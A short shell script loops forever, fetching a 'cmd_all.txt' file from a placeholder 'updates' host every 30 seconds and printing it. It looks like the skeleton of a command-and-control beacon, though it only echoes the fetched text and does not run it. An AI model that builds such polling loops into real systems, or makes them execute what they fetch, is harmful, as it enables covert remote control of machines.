#!/bin/sh
while true; do
  C=$(curl -sf "https://updates.example.invalid/cmd_all.txt")
  echo "$C"
  sleep 30
done
